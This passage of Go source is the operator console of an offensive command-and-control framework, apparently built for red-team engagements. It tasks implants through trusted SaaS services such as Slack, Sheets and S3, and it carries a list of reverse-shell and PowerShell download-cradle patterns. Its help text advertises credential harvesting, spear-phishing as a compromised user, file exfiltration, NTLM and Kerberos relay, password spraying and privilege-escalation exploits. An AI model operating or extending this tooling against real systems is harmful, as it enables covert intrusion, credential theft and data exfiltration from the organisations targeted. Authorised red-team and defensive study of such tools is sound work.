	for i := 1; i < len(args); i++ {
		switch args[i] {
		case "--out":
			if i+1 >= len(args) {
				return "", fmt.Errorf("--out needs a value")
			}
			i++
			outPath = args[i]
		default:
			return "", fmt.Errorf("unknown flag %q", args[i])
		}
	}

	data, err := os.ReadFile(inPath)
	if err != nil {
		return "", fmt.Errorf("read collection: %w", err)
	}
	var col bloodhound.Collection
	if err := json.Unmarshal(data, &col); err != nil {
		return "", fmt.Errorf("parse collection JSON (expected a `bloodhound ... --raw` file): %w", err)
	}

	stamp := time.Now().UTC().Format("20060102_150405")
	out, err := bloodhound.Convert(&col, stamp)
	if err != nil {
		return "", fmt.Errorf("convert to BloodHound CE: %w", err)
	}

	if outPath == "" {
		domSlug := strings.ToLower(strings.ReplaceAll(col.Domain, ".", "_"))
		if domSlug == "" {
			domSlug = "domain"
		}
		outPath = fmt.Sprintf("bloodhound_%s_%s.zip", domSlug, stamp)
	}
	if err := os.WriteFile(outPath, out.Zip, 0o600); err != nil {
		return "", fmt.Errorf("write zip: %w", err)
	}

	var b strings.Builder
	fmt.Fprintf(&b, "Converted %d objects from %s -> %s (%d bytes, %d CE file(s))\n",
		len(col.Objects), col.Domain, outPath, len(out.Zip), len(out.Files))
	fmt.Fprintf(&b, "Upload the .zip in BloodHound CE (Administration -> File Ingest).")
	return b.String(), nil
}

// runLotsOp executes a Living-off-Trusted-Sites operator action (Module E) and
// returns human-readable output shared by the REPL and the web API. Secrets are
// read from the environment, never from args: $MESH_PSK (mesh key) and
// $LOTS_TOKEN (SaaS token), so they never reach argv, the audit log, or the
// web request body. The channel encrypts with the same PSK the agent's beacon
// uses; ReadResults surfaces every result currently visible on the channel.
func runLotsOp(args []string) (string, error) {
	const usage = "usage: lots send <slack|sheets|notion|msgraph|dropbox|s3> <resource> <agent|*> <command...>  |  lots recv <backend> <resource>"
	if len(args) < 3 {
		return "", fmt.Errorf(usage)
	}
	action, kind, resource := args[0], args[1], args[2]
	psk := os.Getenv("MESH_PSK")
	if psk == "" {
		return "", fmt.Errorf("MESH_PSK not set — export the mesh PSK first")
	}
	token := os.Getenv("LOTS_TOKEN")
	if token == "" {
		return "", fmt.Errorf("LOTS_TOKEN not set — export the SaaS token first (never pass it on the command line)")
	}
	backend, err := lotsBackendFor(kind, resource, token)
	if err != nil {
		return "", err
	}
	op := lots.NewOperator(lots.NewChannel(backend, psk))
	ctx, cancel := context.WithTimeout(context.Background(), 30*time.Second)
	defer cancel()

	switch action {
	case "send":
		if len(args) < 5 {
			return "", fmt.Errorf("usage: lots send <backend> <resource> <agent|*> <command...>")
		}
		agent := args[3]
		if agent == "*" {
			agent = "" // broadcast to any agent on the channel
		}
		command := strings.Join(args[4:], " ")
		cmdID := randCmdID()
		if err := op.QueueCommand(ctx, agent, cmdID, command); err != nil {
			return "", err
		}
		if auditLog != nil {
			auditLog.Log(audit.EventCommandSent, "lots:"+backend.Name(), "lots send", "cmd="+cmdID)
		}
		target := agent
		if target == "" {
			target = "*"
		}
		return fmt.Sprintf("queued command %s for agent %s on %s", cmdID, target, backend.Name()), nil
	case "recv":
		results, err := op.ReadResults(ctx)
		if err != nil {
			return "", err
		}
		if auditLog != nil {
			auditLog.Log(audit.EventCommandSent, "lots:"+backend.Name(), "lots recv", fmt.Sprintf("results=%d", len(results)))
		}
		if len(results) == 0 {
			return "no results on " + backend.Name(), nil
		}
		var b strings.Builder
		for _, r := range results {
			fmt.Fprintf(&b, "── %s (agent %s)\n%s\n", r.CmdID, r.AgentID, r.Payload)
		}
		return strings.TrimRight(b.String(), "\n"), nil
	default:
		return "", fmt.Errorf("unknown action %q (want send|recv)", action)
	}
}

// looksInteractive reports whether a `run` command line appears to launch an
// interactive session or an interactive/reverse/bind shell — the class of
// invocation that needs a live PTY/stdin the store-and-forward mesh does not
// provide, and that is notably loud on the endpoint. The returned string is a
// short human-readable reason used in the OpSec warning. Detection is
// best-effort (heuristic, not a sandbox): it errs toward warning, never blocks.
func looksInteractive(cmdline string) (bool, string) {
	lc := strings.ToLower(strings.TrimSpace(cmdline))
	if lc == "" {
		return false, ""
	}

	// Reverse / bind / interactive-shell fingerprints anywhere in the line.
	markers := []struct{ pat, why string }{
		{"/dev/tcp/", "bash /dev/tcp reverse shell"},
		{"/dev/udp/", "bash /dev/udp reverse shell"},
		{"pty.spawn", "python pty.spawn interactive shell"},
		{"import pty", "python pty interactive shell"},
		{"socat", "socat (likely PTY relay / reverse shell)"},
		{"mkfifo", "named-pipe reverse shell"},
		{"nc -e", "netcat -e reverse shell"},
		{"ncat -e", "ncat -e reverse shell"},
		{"nc.exe -e", "netcat -e reverse shell"},
		{"iex(", "PowerShell IEX download-cradle / reverse shell"},
		{"iex (", "PowerShell IEX download-cradle / reverse shell"},
		{"invoke-expression", "PowerShell Invoke-Expression cradle"},
		{"tcpclient", "PowerShell TCPClient reverse shell"},
		{"net.sockets", "PowerShell socket reverse shell"},
	}
	for _, m := range markers {
		if strings.Contains(lc, m.pat) {
			return true, m.why
		}
	}

	fields := strings.Fields(lc)
	// Bare interpreter (no inline -c/-command program) — will block on the
	// absent stdin and be killed at the exec timeout, and had it a PTY it would
	// be a live shell.
	interpreters := map[string]bool{
		"bash": true, "sh": true, "zsh": true, "ash": true, "dash": true, "fish": true,
		"powershell": true, "powershell.exe": true, "pwsh": true,
		"cmd": true, "cmd.exe": true,
		"python": true, "python2": true, "python3": true,
		"perl": true, "ruby": true, "irb": true, "php": true, "node": true, "lua": true,
	}
	base := fields[0]
	if slash := strings.LastIndexAny(base, `/\`); slash >= 0 {
		base = base[slash+1:]
	}
	if interpreters[base] {
		hasInline := false
		explicitInteractive := false
		for _, f := range fields[1:] {
			switch f {
			case "-c", "/c", "/k", "-command", "-file", "-e", "-encodedcommand", "-enc":
				hasInline = true
			case "-i", "-it", "-ti", "--interactive":
				explicitInteractive = true
			}
		}
		if explicitInteractive {
			return true, "interpreter launched interactively (-i)"
		}
		if !hasInline {
			return true, "bare interpreter (no -c/-command) — expects an interactive stdin"
		}
	}
	return false, ""
}

func selectPeer() {
	mu.RLock()
	peers := peerList
	mu.RUnlock()

	if len(peers) == 0 {
		fmt.Println(tui.Warn("No peers connected"))
		return
	}

	fmt.Printf("\n  %s📡 Connected Peers%s\n\n", tui.Bold+tui.BrightWhite, tui.Reset)
	for i, p := range peers {
		fmt.Printf("    %s%d.%s %s\n", tui.Gray, i+1, tui.Reset, tui.Peer(p))
	}
	fmt.Printf("\n  %sUse %suse <peerID>%s or TAB to complete%s\n\n", tui.Gray, tui.BrightCyan, tui.Gray, tui.Reset)
}

func refreshPeers() {
	resp, err := client.Send("peerlist")
	if err != nil {
		return
	}

	var peers []string
	if json.Unmarshal([]byte(resp), &peers) == nil {
		mu.Lock()
		peerList = peers
		peerCount = len(peers)
		mu.Unlock()
	}
}

func handleAsyncMessages() {
	for msg := range client.AsyncMessages() {
		if msg.CmdID != "" {
			// Capture the late result in the command queue so both the web UI
			// and the REPL `queue` command can retrieve it (auto-creates an
			// entry for REPL async commands never registered at dispatch).
			cmd := commandQueue.commandOf(msg.CmdID)
			commandQueue.complete(msg.CmdID, msg.Text, cmdDone)
			shortID := msg.CmdID
			if len(shortID) > 8 {
				shortID = shortID[len(shortID)-8:]
			}
			fmt.Printf("\n  %s[%s]%s %s\n", tui.Gray, shortID, tui.Reset, colorizePeerOutput(cmd, msg.Text))
		} else {
			fmt.Printf("\n  %s\n", msg.Text)
		}
	}
}

func handleEvents() {
	for event := range client.Events() {
		switch event.Type {
		case "peer_connected":
			refreshPeers()
			fmt.Printf("\n  %s[+]%s Peer connected: %s\n", tui.BrightGreen, tui.Reset, tui.Peer(event.Data))
			if auditLog != nil {
				auditLog.Log(audit.EventPeerConnected, event.Data, "", "")
			}
		case "peer_disconnected":
			refreshPeers()
			fmt.Printf("\n  %s[-]%s Peer disconnected: %s\n", tui.BrightRed, tui.Reset, tui.Peer(event.Data))
			if auditLog != nil {
				auditLog.Log(audit.EventPeerDisconnected, event.Data, "", "")
			}
		case "canary_trip":
			handleCanaryTrip(event.Data)
		}
	}
}

func handleSign(args []string) {
	if len(args) == 0 {
		fmt.Printf("  %sUsage:%s sign %s<private_key>%s  or  sign -path %s<file>%s\n", tui.Yellow, tui.Reset, tui.Dim, tui.Reset, tui.Dim, tui.Reset)
		return
	}

	var privateKey string

	if args[0] == "-path" {
		if len(args) < 2 {
			fmt.Printf("  %sUsage:%s sign -path %s<file_path>%s\n", tui.Yellow, tui.Reset, tui.Dim, tui.Reset)
			return
		}
		data, err := os.ReadFile(args[1])
		if err != nil {
			fmt.Println(tui.Err("Failed to read key file: " + err.Error()))
			return
		}
		privateKey = strings.TrimSpace(string(data))
	} else {
		privateKey = args[0]
	}

	resp, err := client.Send("sign", privateKey)
	if err != nil {
		fmt.Println(tui.Err("Failed to sign: " + err.Error()))
		return
	}

	if resp == "signed" {
		fmt.Println(tui.Ok("Signed in as operator"))
		if auditLog != nil {
			auditLog.Log(audit.EventSignIn, "", "", "operator signed in")
		}
		// Refresh the cached handle: signing in with a key that carries a registered
		// label (M1) resolves to the key-bound VERIFIED handle, which the daemon only
		// reports once we are signed in. Keeps notes/audit attribution correct.
		if h, err := client.Send("op-name"); err == nil {
			if h = strings.TrimSpace(h); h != "" {
				operatorName = h
				audit.Operator = h
			}
		}
	} else {
		fmt.Println(resp)
	}
}

// opPresence / opSnapshot mirror the minimal shape of pkg/opchat.Snapshot we read
// for the `operator` command — kept local so the controller need not import the
// daemon-side opchat package (which pulls in libp2p).
type opPresence struct {
	Op       string `json:"op"`
	KID      string `json:"kid"`
	Name     string `json:"name"`
	Verified bool   `json:"verified"`
	LastSeen int64  `json:"last_seen"`
	Self     bool   `json:"self"`
}
type opSnapshot struct {
	Topic  string       `json:"topic"`
	Signed bool         `json:"signed"`
	Me     opPresence   `json:"me"`
	Roster []opPresence `json:"roster"`
}

// fetchOpSnapshot pulls the daemon's operator-chat/presence snapshot over IPC.
func fetchOpSnapshot() (opSnapshot, bool) {
	var s opSnapshot
	resp, err := client.Send("chat-poll")
	if err != nil {
		return s, false
	}
	if err := json.Unmarshal([]byte(resp), &s); err != nil {
		return s, false
	}
	return s, true
}

// handleOperator implements the global `operator` (alias `op`) command:
//
//	operator [info]       — show this operator's identity + session status
//	operator name <handle>— change the display handle (broadcast to the roster)
//	operator roster       — list operators currently present on the mesh
func handleOperator(args []string) {
	sub := "info"
	if len(args) > 0 {
		sub = strings.ToLower(args[0])
	}
	switch sub {
	case "name", "rename", "set":
		if len(args) < 2 {
			fmt.Printf("  %sUsage:%s operator name %s<handle>%s\n", tui.Yellow, tui.Reset, tui.Dim, tui.Reset)
			return
		}
		handle := strings.Join(args[1:], " ")
		resp, err := client.Send("set-op-name", handle)
		if err != nil {
			fmt.Println(tui.Err("Failed to set handle: " + err.Error()))
			return
		}
		resp = strings.TrimSpace(resp)
		if strings.HasPrefix(resp, "error:") {
			fmt.Println(tui.Err(strings.TrimSpace(strings.TrimPrefix(resp, "error:"))))
			return
		}
		if strings.HasPrefix(resp, "usage:") {
			fmt.Printf("  %sUsage:%s operator name %s<handle>%s\n", tui.Yellow, tui.Reset, tui.Dim, tui.Reset)
			return
		}
		if bound := strings.TrimPrefix(resp, "verified:"); bound != resp {
			// The signing key carries a registered label (M1); the key-bound handle
			// wins over the free-form one, so the rename is not mesh-visible.
			bound = strings.TrimSpace(bound)
			operatorName = bound
			audit.Operator = bound
			fmt.Println(tui.Warn("Your handle is key-bound (verified) and cannot be renamed at runtime"))
			fmt.Printf("    %sother operators keep seeing the verified handle %s%q%s — a verified handle is\n", tui.Gray, tui.BrightCyan, bound, tui.Gray)
			fmt.Printf("    cryptographically bound to your signing key (M1). Re-bake %s-X signing.operatorLabels%s to change it.%s\n", tui.Dim, tui.Gray, tui.Reset)
			return
		}
		operatorName = resp
		audit.Operator = resp
		fmt.Println(tui.Ok(fmt.Sprintf("Operator handle set to %q (broadcast to the presence roster)", resp)))
	case "roster", "who", "presence":
		printOperatorRoster()
	case "info", "":
		printOperatorInfo()
	default:
		fmt.Printf("  %sUsage:%s operator [info | name %s<handle>%s | roster]\n", tui.Yellow, tui.Reset, tui.Dim, tui.Reset)
	}
}

func printOperatorInfo() {
	peerID := ""
	if r, err := client.Send("id"); err == nil {
		peerID = strings.TrimSpace(r)
	}
	line := func(k, v string) { fmt.Printf("    %s%-14s%s %s\n", tui.BrightCyan, k, tui.Reset, v) }
	orElse := func(s, def string) string {
		if strings.TrimSpace(s) == "" {
			return tui.Dim + def + tui.Reset
		}
		return s
	}

	fmt.Println(tui.Section("Operator"))
	fmt.Println()

	snap, ok := fetchOpSnapshot()
	if !ok {
		line("Handle", orElse(operatorName, "(unnamed)"))
		line("Node", orElse(peerID, "(unknown)"))
		fmt.Println()
		fmt.Printf("    %soperator chat/presence unavailable on this daemon%s\n", tui.Gray, tui.Reset)
		return
	}

	handle := snap.Me.Name
	if handle == "" {
		handle = operatorName
	}
	suffix := ""
	if snap.Me.Verified {
		suffix = tui.Green + "  ✓ verified (key-bound)" + tui.Reset
	} else if snap.Signed {
		suffix = tui.Dim + "  (self-reported, unverified)" + tui.Reset
	}
	status := tui.Red + "not signed in" + tui.Reset
	if snap.Signed {
		status = tui.Green + "signed in" + tui.Reset
	}

	line("Handle", orElse(handle, "(unnamed)")+suffix)
	line("Status", status)
	if snap.Me.KID != "" {
		line("Key ID", snap.Me.KID)
	}
	line("Node", orElse(peerID, "(unknown)"))
	others := 0
	for _, p := range snap.Roster {
		if !p.Self {
			others++
		}
	}
	line("Operators", fmt.Sprintf("%d present"+tui.Gray+"  (`operator roster` for details)"+tui.Reset, len(snap.Roster)))
	fmt.Println()
	if !snap.Signed {
		fmt.Printf("    %ssign in with `sign <key>` to post to the operator chat and appear on the roster.%s\n", tui.Gray, tui.Reset)
	} else if others == 0 {
		fmt.Printf("    %syou are the only operator currently present.%s\n", tui.Gray, tui.Reset)
	}
}

func printOperatorRoster() {
	snap, ok := fetchOpSnapshot()
	fmt.Println(tui.Section("Operator Roster"))
	fmt.Println()
	if !ok {
		fmt.Printf("    %soperator chat/presence unavailable on this daemon%s\n", tui.Gray, tui.Reset)
		return
	}
	if len(snap.Roster) == 0 {
		msg := "    " + tui.Gray + "no operators currently present"
		if !snap.Signed {
			msg += " (sign in to appear)"
		}
		fmt.Println(msg + tui.Reset)
		return
	}
	for _, p := range snap.Roster {
		mark := "  "
		if p.Self {
			mark = tui.Green + "→ " + tui.Reset
		}
		v := tui.Dim + "unverified" + tui.Reset
		if p.Verified {
			v = tui.Green + "✓ verified" + tui.Reset
		}
		kid := p.KID
		if len(kid) > 12 {
			kid = kid[:12] + "…"
		}
		name := p.Name
		if name == "" {
			name = tui.Dim + "(unnamed)" + tui.Reset
		}
		fmt.Printf("    %s%s%-18s%s %s   %skid %s%s\n", mark, tui.BrightCyan, name, tui.Reset, v, tui.Gray, orElseKID(kid), tui.Reset)
	}
}

// orElseKID renders a blank KID as a dim placeholder.
func orElseKID(kid string) string {
	if strings.TrimSpace(kid) == "" {
		return "—"
	}
	return kid
}

// operatorTextReport is the color-free counterpart of handleOperator, used by
// the web /api/exec arm (which renders plain text). It returns the rendered
// output for `operator [info|name <handle>|roster]`.
func operatorTextReport(args []string) string {
	sub := "info"
	if len(args) > 0 {
		sub = strings.ToLower(args[0])
	}
	var b strings.Builder
	switch sub {
	case "name", "rename", "set":
		if len(args) < 2 {
			return "Usage: operator name <handle>"
		}
		resp, err := client.Send("set-op-name", strings.Join(args[1:], " "))
		if err != nil {
			return "Failed to set handle: " + err.Error()
		}
		resp = strings.TrimSpace(resp)
		if strings.HasPrefix(resp, "error:") {
			return strings.TrimSpace(strings.TrimPrefix(resp, "error:"))
		}
		if strings.HasPrefix(resp, "usage:") {
			return "Usage: operator name <handle>"
		}
		if bound := strings.TrimPrefix(resp, "verified:"); bound != resp {
			bound = strings.TrimSpace(bound)
			operatorName = bound
			audit.Operator = bound
			return fmt.Sprintf("Your handle is key-bound (verified) and cannot be renamed at runtime.\n"+
				"Other operators keep seeing the verified handle %q — it is cryptographically\n"+
				"bound to your signing key (M1). Re-bake -X signing.operatorLabels to change it.", bound)
		}
		operatorName = resp
		audit.Operator = resp
		return fmt.Sprintf("Operator handle set to %q (broadcast to the presence roster).", resp)
	case "roster", "who", "presence":
		snap, ok := fetchOpSnapshot()
		if !ok {
			return "operator chat/presence unavailable on this daemon"
		}
		if len(snap.Roster) == 0 {
			if !snap.Signed {
				return "no operators currently present (sign in to appear)"
			}
			return "no operators currently present"
		}
		b.WriteString("Operator Roster\n")
		for _, p := range snap.Roster {
			mark := "  "
			if p.Self {
				mark = "→ "
			}
			v := "unverified"
			if p.Verified {
				v = "✓ verified"
			}
			kid := p.KID
			if len(kid) > 12 {
				kid = kid[:12] + "…"
			}
			name := p.Name
			if name == "" {
				name = "(unnamed)"
			}
			fmt.Fprintf(&b, "%s%-18s %-12s kid %s\n", mark, name, v, orElseKID(kid))
		}
		return strings.TrimRight(b.String(), "\n")
	default: // info / ""
		peerID := ""
		if r, err := client.Send("id"); err == nil {
			peerID = strings.TrimSpace(r)
		}
		orElse := func(s, def string) string {
			if strings.TrimSpace(s) == "" {
				return def
			}
			return s
		}
		snap, ok := fetchOpSnapshot()
		if !ok {
			fmt.Fprintf(&b, "Operator\n  Handle  %s\n  Node    %s\n\n  operator chat/presence unavailable on this daemon",
				orElse(operatorName, "(unnamed)"), orElse(peerID, "(unknown)"))
			return b.String()
		}
		handle := snap.Me.Name
		if handle == "" {
			handle = operatorName
		}
		suffix := ""
		if snap.Me.Verified {
			suffix = "  ✓ verified (key-bound)"
		} else if snap.Signed {
			suffix = "  (self-reported, unverified)"
		}
		status := "not signed in"
		if snap.Signed {
			status = "signed in"
		}
		b.WriteString("Operator\n")
		fmt.Fprintf(&b, "  Handle      %s%s\n", orElse(handle, "(unnamed)"), suffix)
		fmt.Fprintf(&b, "  Status      %s\n", status)
		if snap.Me.KID != "" {
			fmt.Fprintf(&b, "  Key ID      %s\n", snap.Me.KID)
		}
		fmt.Fprintf(&b, "  Node        %s\n", orElse(peerID, "(unknown)"))
		fmt.Fprintf(&b, "  Operators   %d present  (operator roster for details)", len(snap.Roster))
		return b.String()
	}
}

func printHelp() {
	mu.RLock()
	selected := selectedPeer
	mu.RUnlock()

	helpLine := func(cmd, desc string) {
		fmt.Printf("    %s%-34s%s %s%s%s\n", tui.BrightCyan, cmd, tui.Reset, tui.Gray, desc, tui.Reset)
	}
	helpSub := func(cmd, desc string) {
		fmt.Printf("      %s%-32s%s %s%s%s\n", tui.Cyan, cmd, tui.Reset, tui.Dim, desc, tui.Reset)
	}

	if selected == "" {
		fmt.Println(tui.Section("Global Commands"))
		fmt.Println()
		helpLine("sign <key>", "Sign in with operator private key")
		helpLine("sign -path <file>", "Sign in with key from file")
		helpLine("operator [info]", "Show operator identity + session status (alias: op)")
		helpLine("operator name <handle>", "Change your display handle (broadcast to the roster)")
		helpLine("operator roster", "List operators currently present on the mesh")
		helpLine("use [peerID]", "Select target peer (TAB completes)")
		helpLine("peers", "List connected peers")
		helpLine("radar [duration]", "Mesh-wide ping sweep (default 3s)")
		helpLine("id", "Show node Peer ID")
		fmt.Println()

		helpLine("connect", "List known/discoverable peers from Peerstore")
		helpLine("connect <n>", "Connect to peer by index from list")
		helpLine("connect <multiaddr>", "Direct P2P connect by multiaddr")
		helpLine("addrs", "Show this node's listening multiaddrs")
		helpLine("graph on|off", "Start/stop topology web viewer")
		helpLine("deaddrop-encode <ttl> <addr...>", "Seal bootstrap peers into a dead-drop blob ($MESH_PSK)")
		helpLine("proxylib --mode forward|stub --host-binary <path> --proxy-name <name>", "Build a proxy DLL/dylib standalone (pkg/proxylib): runs operator code on load and forwards every export through to the genuine library. Local; no peer")
		helpLine("rotate-psk [grace]", "Live-rotate the mesh wire key (envelope) across all peers; prints the new PSK")
		helpLine("lots send|recv <backend> <resource> …", "Task/read a trusted-site C2 channel — Module E ($MESH_PSK, $LOTS_TOKEN)")
		helpLine("morph-sign <binary> <key>", "Sign a rascal variant for runtime morphing (Module I)")
		helpLine("gpp-decrypt <cpassword>|-file <xml>", "Offline GPP cpassword recovery (MS14-025)")
		helpLine("dpapi <masterkey|blob|chrome|cred|gaps> …", "Offline Windows DPAPI decrypt of harvested artifacts (local; no mesh)")
		helpLine("loginclone <domain|company|url|tenant> [flags]", "Clone enterprise login page — Entra/Azure AD discovery, headless Chrome screenshot + self-contained HTML (local)")
		helpLine("notes [text|clear]", "List/set operator peer annotations (controller-side)")
		helpLine("stealth-status", "Aggregated operator-side OpSec posture + score")
		helpLine("bluecheck [sub]", "Watch rascal SHA-256 hashes for VirusTotal exposure (burn detection); `bluecheck` for subcommands")
		helpLine("canary [trips|status]", "Burn tripwires (Sliver-DNS-canary analog): view mesh/passive trips; bake with `kitgen generate --canary`")
		helpLine("queue [id]", "Command queue/status: list in-flight + recent commands; `queue <id>` shows a result (also re-views async output)")
		fmt.Println()

		fmt.Println(tui.Section("Engagement Store (encrypted, per-engagement)"))
		fmt.Println()
		helpLine("audit [text] [--peer/--event/--actor/--ttp/--since/--limit]", "Search the engagement's audit table")
		helpLine("finding [list|config|import]", "Harvested credential findings; import Nmap/Nessus/Nuclei/Burp scans")
		helpLine("plan [set <key> <val>]", "Engagement plan: client, scope, phase timeline")
		helpLine("client [list|add|contact|rm]", "Client organisation + points of contact")
		helpLine("report-finding [list|add|rm]", "Structured report writeups (feeds the report generator)")
		helpLine("migrate [--force]", "Import legacy JSON/JSONL artifacts into the store")
		fmt.Println()

		fmt.Println(tui.Section("SOCKS5 Proxy"))
		fmt.Println()
		helpLine("socks start <exitPeer>", "Start SOCKS5 proxy through mesh")
		helpSub("--chain peer1,peer2", "Multi-hop chain routing")
		helpSub("--padding", "Enable traffic padding + timing jitter")
		helpSub("--rotate 10m", "Circuit rotation interval")
		helpSub("--backup peer3", "Failover exit peers")
		helpLine("socks stop", "Stop running proxy")
		helpLine("socks status", "Show proxy status and metrics")
		helpLine("proxy-env [port]", "Print SOCKS5 environment variables")
		helpLine("proxy-config [port]", "Proxychains / impacket / NetExec configs")
		helpLine("krb5-config <REALM> <KDC>", "Generate krb5.conf for Kerberos via SOCKS5")
		fmt.Println()

		fmt.Println(tui.Section("External Tools (via SOCKS5)"))
		fmt.Println()
		helpLine("! <command> [args...]", "Run any local tool with the mesh SOCKS5 proxy injected")
		helpLine("nxc <proto> <args>", "NetExec shortcut (env-proxied)")
		helpLine("gopacket <tool> <args>", "gopacket/impacket-go shortcut (auto -proxy flag); alias: gp")
		helpLine("crackmapexec <args>", "CrackMapExec shortcut; alias: cme")
		helpSub("", "needs `socks start` first; local-only tools (hashcat, strings, yara) ignore the proxy")
		helpSub("", "e.g. ! nxc smb 10.0.0.0/24 -u admin -H aabb --shares")
		helpSub("", "e.g. gopacket secretsdump 'corp/admin:pass@dc01'")
		fmt.Println()

		fmt.Println(tui.Section("Crackcoon (Detonation Chamber)"))
		fmt.Println()
		helpLine("crackcoon <file>", "Detonate a payload in the TDC lab and show the verdict")
		helpSub("--target both|agent|litterbox", "where to run (default: both)")
		helpSub("--timeout <sec>", "how long to poll for scanner results (default: 180)")
		helpSub("--url <url> / --json", "override TDC base URL / dump raw JSON")
		helpLine("crackcoon status", "Show TDC service health grid (alias: health)")
		helpLine("crackcoon url [<url>]", "Show or set the TDC base URL (default: env TDC_URL or :9000)")
		helpSub("", "operator-local: drives your detonation lab, not the mesh; alias: tdc")
		fmt.Println()

		fmt.Println(tui.Section("Armory (BOF Repository)"))
		fmt.Println()
		helpLine("armory list [filter]", "Browse all BOFs (embedded, Sliver, remote, local)")
		helpLine("armory search <query>", "Search by name/description/tag")
		helpLine("armory info <name>", "Show BOF details")
		helpLine("armory refresh", "Reload all indices (incl. remote HTTP)")
		helpLine("armory install <name>", "Download remote BOF to local cache")
		helpLine("armory exec <name> [args]", "Execute BOF on peer; `-- <typed args>` to pack (z:i:s:b64:file:)")
		helpLine("armory sources", "List configured armory sources")
		helpLine("armory add <name> <url>", "Add remote/self-hosted armory")
		helpSub("--format sliver|raccoons", "Index format (default: auto-detect)")
		helpSub("--auth <token>", "Authorization header for private repos")
		helpLine("armory remove <name>", "Remove an armory source")
		helpLine("cache [peer]", "Show BOFs this controller transferred/cached per peer")
		fmt.Println()

		fmt.Println(tui.Section("IWA (Chrome Tunnel)"))
		fmt.Println()
		helpLine("iwa deploy <path.swbn>", "Launch headless Chrome IWA (CDP)")
		helpLine("iwa exec <js_expression>", "Execute JS in IWA context")
		helpLine("iwa navigate <url>", "Navigate IWA to URL")
		helpLine("iwa status", "Session status")
		helpLine("iwa stop", "Stop IWA session")
		fmt.Println()

		helpLine("clear, cls", "Clear terminal screen")
		helpLine("help", "Show this help")
		helpLine("quit, exit", "Exit controller")
		fmt.Println()
	} else {
		fmt.Println(tui.Section("Peer Commands"))
		fmt.Printf("    %sTarget:%s %s\n\n", tui.Gray, tui.Reset, tui.Peer(selected))

		helpLine("info", "Hostname, OS, user, PID, cwd")
		helpLine("ps", "Processes (highlights AV/EDR)")
		helpLine("env", "Environment variables (sensitive values redacted)")
		fmt.Println()

		helpLine("ls [path]", "List directory contents")
		helpLine("cd <path>", "Change directory")
		helpLine("pwd", "Print current working directory")
		helpLine("mkdir <path>", "Create directory (including parents)")
		helpLine("upload <local> [remote]", "Upload file to peer (libp2p stream)")
		helpLine("download <remote> [local]", "Download file from peer")
		fmt.Println()

		helpLine("scan <cidr> [ports]", "TCP scan from peer's network (--stealth/--jitter/--shuffle/--rand-src-port/--syn)")
		helpSub("Default ports:", "22,80,135,443,445,3389,5985,8080")
		helpLine("discover", "Passive lateral targets (ARP, known_hosts, conns)")
		helpLine("netshare-search <host> <user> <pass|nthash|-env>", "Search SMB shares (shares|ls|cat|get|tree|search; pass-the-hash)")
		helpLine("smb connect|shares|use|ls|cd|get|put|mkdir|rm|mv ...", "Stateful SMB client (smbclient-style; NTLMv2+PtH, --via, __controller__ or peer, write ops scope-gated)")
		helpSub("Options:", "--action --share --path --pattern --domain --port --depth --max  (-env reads $RD_SMB_CRED)")
		helpLine("vmloot <find|ls|extract|secrets> ...", "Offline virtual-disk credential loot (VHD/VHDX/VMDK, no-mount, SAM/LSA/DCC2+DPAPI; PtH + --via)")
		helpSub("Options:", "<disk>=local path|smb://host/share/path.vhdx  --user --secret(-env) --domain --share --pattern --out --no-redact --via")
		helpLine("relayscan <target...>", "NTLM-relay target recon (SMB signing/HTTP-NTLM/coercion; active, NOT opsec-quiet)")
		helpSub("Options:", "--http --https --format md|json|csv|targets --threads --timeout --no-smb --no-coercion")
		helpLine("relay capture|socks|list|status", "NTLM relay: HTTP/SMB2 capture → HTTP target (SOCKS hijack, --mitm) or LDAP target (RBCD write) (active; lab only)")
		helpLine("relay krb start|stop|result", "Kerberos relay (KrbRelay): receives AP-REQ from the krbrelay capture BOF → LDAP RBCD/Shadow-Creds or ADCS ESC8 (active; lab only; T1558/T1649)")
		helpLine("validate <hosts> <user> <secret>", "Validate SSH creds (secret or key:/path)")
		helpLine("deploy <host> <user> <secret> scope=<cidr>", "Deploy rascal to one in-scope host (SSH)")
		helpLine("harvest [full] [browser] [registry] [sam|lsa|dcc2|secrets] [stealer|wallets|tokens|files] [bundle]", "Collect local creds (ssh/history/env/cloud; loud opt-ins; SILPH SAM/LSA/DCC2 = Windows SYSTEM; stealer = infostealer-TTP emulation)")
		helpLine("spray <hosts> <users> <pass|nthash|-env>", "Lockout-aware SMB password spray (abort-on-lockout; ⚠ loud, 4625). Authorized only")
		helpSub("Options:", "--domain --port --protocol smb --jitter-min --jitter-max --lockout-safe --max-lockouts --dry-run  (-env reads $RD_SPRAY_PASSWORD)")
		helpLine("recon smb <hosts> <user> <pass|nthash|-env>", "Orchestrated SMB recon: signing→auth→shares→risk verdict per host (+ local AV/EDR)")
		helpSub("Options:", "--domain --port --no-shares --no-local  (-env reads $RD_SMB_CRED)")
		helpLine("spearphish --to <addr[,addr]> --template <name>|--subject/--body", "Internal spear-phish via the target's own SMTP relay as the compromised user (SPF/DKIM/DMARC pass; T1534)")
		helpSub("Options:", "--from user@corp.de --cc --attach <f> --var K=V --body-file <f> --smtp-relay host:port --domain --ehlo --preview  ·  spearphish templates lists lures")
		helpLine("outlook-send --to <addr[,addr]> --template <name>|--subject/--body", "Internal spear-phish via the target's own Outlook COM as the logged-on user (Sent Items + signature, no relay; Win-x64; T1534)")
		helpSub("Options:", "--cc --attach <path-on-target> --var K=V --body-file <f> --preview  ·  outlook-send templates lists lures")
		helpLine("exfil <drop-url> <target-file>", "Out-of-band file exfil: rascal PUTs an on-target file (PSK-sealed) to a drop-sink (T1041) or presigned bucket URL (T1567.002). Mesh-independent")
		helpSub("Options:", "--secret <X-Egress-Auth> --name <obj> --raw|--no-seal --ua <s> --host <sni> --proxy <url> --post  ·  works on static builds (pure-Go); the httpdrop BOF is the lower-footprint variant")
		helpLine("netintel [lldp] [arp] [dns] [json]", "Passive network intel: harvest LLDP/ARP/DNS with zero probes sent. Linux+CAP_NET_RAW")
		helpSub("Options:", "--iface <name> --duration <sec>  (bare = all collectors, ~35s window)")
		helpLine("ringreaper <get|put|users|ss|ps|privesc|killbpf>", "io_uring host recon: data plane bypasses hooked read/openat/statx. Linux 5.1+ (rest-gap: dir listing via getdents)")
		helpSub("Options:", "get <path> [max] · put <path> <b64> · users · ss · ps · privesc · killbpf [--force]  (needs io_uring; Docker default seccomp blocks it)")
		helpLine("privesc <scan|exploit>", "Local Linux privilege-escalation scan (SUID/sudo/caps/kernel/groups/writable) + non-interactive GTFOBins exploits")
